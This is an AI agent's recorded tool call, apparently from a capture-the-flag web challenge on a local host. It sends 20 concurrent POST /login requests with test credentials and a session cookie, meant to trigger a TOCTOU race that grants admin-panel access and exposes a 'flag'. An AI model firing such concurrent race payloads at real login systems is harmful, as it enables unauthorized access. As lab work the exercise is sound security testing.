# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"并发 test:test 登录与 admin_panel 访问制造 TOCTOU 竞态","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":20,"fuzztag":true,"keyword":"flag","max-body-size":2048,"max-requests":20,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32881\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: session=hiUlcCexPbhMfO9zA2UgwbFJvtSqGMtoEAkgfx10fgk\r\nContent-Length: 27\r\n\r\n{{params(body)}}\r\n\r\n","variables":{"body":["username=test\u0026password=test","x"]}},"identifier":"race_login_concurrent"}
```

